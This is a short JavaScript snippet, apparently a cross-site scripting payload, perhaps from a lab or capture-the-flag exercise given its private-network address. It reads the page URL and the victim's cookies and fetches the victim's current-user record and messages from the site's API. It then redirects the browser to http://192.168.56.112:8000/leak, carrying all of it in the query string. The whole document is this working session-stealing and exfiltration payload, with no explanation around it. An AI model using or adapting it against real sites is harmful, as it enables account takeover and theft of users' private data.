(async () => {
  let data = "";

  try {
    data += "URL=" + location.href + "\n";
    data += "COOKIE=" + document.cookie + "\n";

    try {
      const user = await fetch("/api/current_user");
      data += "CURRENT_USER=" + await user.text() + "\n";
    } catch (e) {
      data += "CURRENT_USER_ERROR=" + e + "\n";
    }

    try {
      const msg = await fetch("/api/messages");
      data += "MESSAGES=" + await msg.text() + "\n";
    } catch (e) {
      data += "MESSAGES_ERROR=" + e + "\n";
    }
  } catch (e) {
    data += "GENERAL_ERROR=" + e;
  }

  location.href = "http://192.168.56.112:8000/leak?d=" + encodeURIComponent(data);
})();
